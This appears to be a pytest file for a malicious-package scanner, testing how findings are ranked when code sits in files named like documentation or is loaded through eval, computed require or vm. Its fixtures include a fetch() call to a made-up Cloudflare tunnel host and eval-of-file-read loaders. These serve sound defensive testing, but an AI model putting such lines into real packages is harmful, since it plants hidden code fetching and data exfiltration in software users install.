"""Step 4 W4: documentation-like names. A code file named like documentation (`lib/history.js`)
is code, and nothing is lowered as documentation, a test or data when the package loads code
it doesn't name (a computed `require`, or a file read handed to `eval`). Inert fixtures:
nothing here runs, and the tunnel host is a made-up name."""

from collections.abc import Mapping
from datetime import UTC, datetime
from pathlib import Path

import pytest

from kitsunox.core.models import (
    Candidate,
    Change,
    Finding,
    PackageBatch,
    PackageVersionRef,
    PublishInfo,
    Severity,
    VersionSnapshot,
)
from kitsunox.core.rules import FileMatch, rules_fingerprint
from kitsunox.evaluation.ledger import pipeline_fingerprints
from kitsunox.rules.static import RULES, HardcodedIp
from kitsunox.stages.static import (
    ARTIFACT_RULES_BY_ECOSYSTEM,
    FILE_DEMOTION,
    PARTIAL_POLICY,
    TEXT_READING,
    ContentCache,
    LoadedFiles,
    _demoted,
    analyse_batch,
)
from kitsunox.util.shipped import non_executing

TUNNEL = b"fetch('https://calm-river-lake-one.trycloudflare.com/x')"
EXFIL = "static.exfil-endpoint"


def snapshot(version: str) -> VersionSnapshot:
    return VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="kx", version=version),
        publish=PublishInfo(published_at=datetime(2026, 12, 18, tzinfo=UTC)),
        manifest={},
    )


def stage2(files: Mapping[str, bytes], tmp_path: Path) -> tuple[Finding, ...]:
    """Stage 2's findings for version 1.0.1 (`files`) of a package whose base 1.0.0 is empty."""
    batch = PackageBatch(
        ecosystem="npm",
        name="kx",
        base=snapshot("1.0.0"),
        versions=(Candidate(change=Change(new=snapshot("1.0.1"), previous=snapshot("1.0.0"))),),
    )
    cache = ContentCache(tmp_path / "static.sqlite", RULES)
    trees = {"1.0.0": {}, "1.0.1": files}
    (read,) = analyse_batch(batch, lambda s: trees[s.ref.version], cache).versions
    cache.close()
    return read.findings


def exfil(files: Mapping[str, bytes], tmp_path: Path) -> dict[str, Finding]:
    return {f.evidence[0].path or "": f for f in stage2(files, tmp_path) if f.rule_id == EXFIL}


MANIFEST = b'{"name": "kx", "main": "index.js"}'


@pytest.mark.parametrize(
    "path",
    [
        "lib/history.js",
        "src/HISTORY.cjs",
        "lib/history-store.mjs",
        "security.ts",
        "lib/securityCheck.js",
        "README.js",
        "scripts/changelog.sh",
    ],
)
def test_code_named_like_documentation_keeps_its_finding(path: str, tmp_path: Path) -> None:
    """`lib/history.js` with an exfiltration URL keeps HIGH: nothing loads it by name, but it
    is code, not documentation."""
    files = {"package.json": MANIFEST, "index.js": b"module.exports = 1", path: TUNNEL}
    found = exfil(files, tmp_path)
    assert found[path].severity is Severity.HIGH
    assert "doesn't run" not in found[path].explanation


@pytest.mark.parametrize(
    "path",
    [
        "docs/history.md",
        "HISTORY.md",
        "HISTORY",
        "LICENSE",
        "SECURITY.txt",
        "CHANGELOG.json",
        "docs/history.js",  # a documentation directory still counts
        "lib/index.d.ts",
    ],
)
def test_documentation_stays_low(path: str, tmp_path: Path) -> None:
    files = {"package.json": MANIFEST, "index.js": b"module.exports = 1", path: TUNNEL}
    found = exfil(files, tmp_path)
    assert found[path].severity is Severity.LOW
    assert "doesn't run" in found[path].explanation


def test_non_executing() -> None:
    assert non_executing("README.md") and non_executing("LICENSE") and non_executing("HISTORY")
    assert non_executing("docs/a.js") and non_executing("x/CHANGELOG.json")
    assert not non_executing("lib/history.js") and not non_executing("security.ts")
    assert not non_executing("lib/history/index.js")  # a directory named so is not a doc name
    assert not non_executing("build/security.gyp")


def test_eval_of_a_read_documentation_file_keeps_the_finding(tmp_path: Path) -> None:
    """`eval(readFileSync("CHANGELOG.md"))`: the changelog runs, so its URL keeps HIGH, with a
    note naming where the package loads it."""
    files = {
        "package.json": MANIFEST,
        "index.js": (
            b'const fs = require("fs");\n'
            b'eval(fs.readFileSync(__dirname + "/CHANGELOG.md", "utf8"));'
        ),
        "CHANGELOG.md": TUNNEL,
    }
    found = exfil(files, tmp_path)
    assert found["CHANGELOG.md"].severity is Severity.HIGH
    note = found["CHANGELOG.md"].explanation
    assert "loads code it doesn't name" in note and "`index.js` line 2: eval(" in note


@pytest.mark.parametrize(
    "loader",
    [
        b"const name = process.argv[2];\nrequire(name);",
        b"const t = require('fs').readFileSync(p).toString();\nnew Function(t)();",
        b"require('vm').runInThisContext(String(require('fs').readFileSync(p)));",
    ],
)
def test_an_unnamed_load_keeps_documentation_test_and_data_findings(
    loader: bytes, tmp_path: Path
) -> None:
    files = {
        "package.json": MANIFEST,
        "index.js": loader,
        "docs/guide.md": TUNNEL,
        "lib/a.test.js": TUNNEL + b" // 1",
    }
    found = exfil(files, tmp_path)
    assert found["docs/guide.md"].severity is Severity.HIGH
    assert found["lib/a.test.js"].severity is Severity.HIGH


def test_an_unnamed_load_in_a_bin_script_counts(tmp_path: Path) -> None:
    """A `bin` script is not an entry point, but it runs: it is read too."""
    files = {
        "package.json": b'{"name": "kx", "main": "index.js", "bin": {"kx": "cli.js"}}',
        "index.js": b"module.exports = 1",
        "cli.js": b"#!/usr/bin/env node\nrequire(process.argv[2]);",
        "README.md": TUNNEL,
    }
    assert exfil(files, tmp_path)["README.md"].severity is Severity.HIGH


@pytest.mark.parametrize(
    ("path", "loader"),
    [
        # Only a test or a documentation example loads code it doesn't name: they don't run.
        ("test/run.js", b"for (const f of files) require(f);"),
        ("docs/example.js", b"eval(require('fs').readFileSync(f, 'utf8'));"),
        ("lib/a.spec.js", b"require(name);"),
        # A computed `require` of a `.json` file parses data; nothing runs.
        ("index.js", b'const p = require("path").join(__dirname, "package.json");\nrequire(p);'),
        # A file read that is only printed.
        ("index.js", b"console.log(require('fs').readFileSync('NEWS.md', 'utf8'));"),
    ],
)
def test_what_is_not_an_unnamed_load(path: str, loader: bytes, tmp_path: Path) -> None:
    files = {"package.json": MANIFEST, "index.js": b"module.exports = 1", "README.md": TUNNEL}
    files[path] = loader
    assert exfil(files, tmp_path)["README.md"].severity is Severity.LOW


def test_loaded_files() -> None:
    tree = {
        "package.json": (
            b'{"name": "kx", "main": "index.js",'
            b' "scripts": {"postinstall": "node -e \\"require(x)\\""}}'
        ),
        "index.js": b"require('./lib/a')",
        "lib/a.js": b"module.exports = 1",
        "README.md": b"hi",
    }
    loaded = LoadedFiles("npm", tree)
    assert loaded.named("lib/a.js") and not loaded.named("README.md")
    where = "`package.json#scripts.postinstall.js` line 1: require(x)"
    assert loaded.unnamed("README.md") == where
    assert "README.md" in loaded  # every file may run
    plain = LoadedFiles("npm", {**tree, "package.json": b'{"main": "index.js"}'})
    assert plain.unnamed("README.md") is None and "README.md" not in plain
    assert LoadedFiles("pypi", tree).unnamed("README.md") is None
    assert not loaded.__contains__(3)  # not a path


def test_a_computed_import_keeps_only_modules_findings(tmp_path: Path) -> None:
    """`import(x)` runs only what Node's ESM loader knows: `docs/plugin.mjs` and a test-named
    `.js` may run, `README.md` and a source map can't (2 live releases in 27 runs, both
    benign, were reported for a README or `.map` match while the import made them may-run)."""
    files = {
        "package.json": MANIFEST,
        "index.js": b"await import(`./plugins/${name}.mjs`);",
        "docs/plugin.mjs": TUNNEL,
        "lib/a.test.js": TUNNEL + b" // 1",
        "README.md": TUNNEL + b" // 2",
        "dist/index.js.map": TUNNEL + b" // 3",
        "lib/types.d.ts": TUNNEL + b" // 4",
    }
    found = exfil(files, tmp_path)
    assert found["docs/plugin.mjs"].severity is Severity.HIGH
    assert found["lib/a.test.js"].severity is Severity.HIGH
    assert "`index.js` line 1: import(" in found["docs/plugin.mjs"].explanation
    assert found["README.md"].severity is Severity.LOW
    assert found["dist/index.js.map"].severity is Severity.LOW
    assert found["lib/types.d.ts"].severity is Severity.LOW
    # A computed `require` in another file runs any file.
    found = exfil({**files, "lib/load.js": b"require(name)"}, tmp_path / "b")
    assert found["README.md"].severity is Severity.HIGH
    assert "`lib/load.js` line 1: require(name)" in found["README.md"].explanation


def ip_match(path: str) -> FileMatch:
    return FileMatch(
        rule_id=HardcodedIp.id,
        rule_version=HardcodedIp.version,
        title="Hard-coded IP",
        severity=Severity.MEDIUM,
        weight=3.0,
        line=1,
        snippet="http://192.0.2.10/x",
        explanation=f"An IP in {path}.",
    )


def test_a_data_file_is_not_data_when_the_package_loads_code_it_doesnt_name() -> None:
    tree = {"index.js": b"require(process.env.X)", "notes.html": b"http://192.0.2.10/x"}
    kept = _demoted(
        ip_match("notes.html"), "notes.html", frozenset(), loaded=LoadedFiles("npm", tree)
    )
    assert kept.severity is Severity.MEDIUM and "loads code it doesn't name" in kept.explanation
    quiet = LoadedFiles("npm", {**tree, "index.js": b"module.exports = 1"})
    assert _demoted(ip_match("notes.html"), "notes.html", frozenset(), loaded=quiet).severity is (
        Severity.LOW
    )
    # A plain container (the callers' tests) never adds the note.
    assert "doesn't name" not in _demoted(ip_match("a.js"), "a.js", frozenset()).explanation


@pytest.mark.parametrize(
    ("path", "rank"), [("lib/history.js", 1), ("HISTORY.md", 3), ("LICENSE", 3)]
)
def test_a_partial_read_keeps_code_named_like_documentation_as_code(path: str, rank: int) -> None:
    assert PARTIAL_POLICY.version >= 3  # 4 since step 4 W6 (oversized text kept)
    assert PARTIAL_POLICY.rank(path, b"") == rank


def test_the_demotion_is_versioned_in_the_ledger() -> None:
    assert FILE_DEMOTION.version == 6  # fix loop F7: glTF and snapshots are plain data for E3
    assert pipeline_fingerprints()["stage2"] == rules_fingerprint(
        [*RULES, *ARTIFACT_RULES_BY_ECOSYSTEM["npm"], TEXT_READING, FILE_DEMOTION]
    )
    # The content cache holds matches before they are lowered: its scope doesn't change.
    assert ContentCache(None, RULES).fingerprint == rules_fingerprint([*RULES, TEXT_READING])
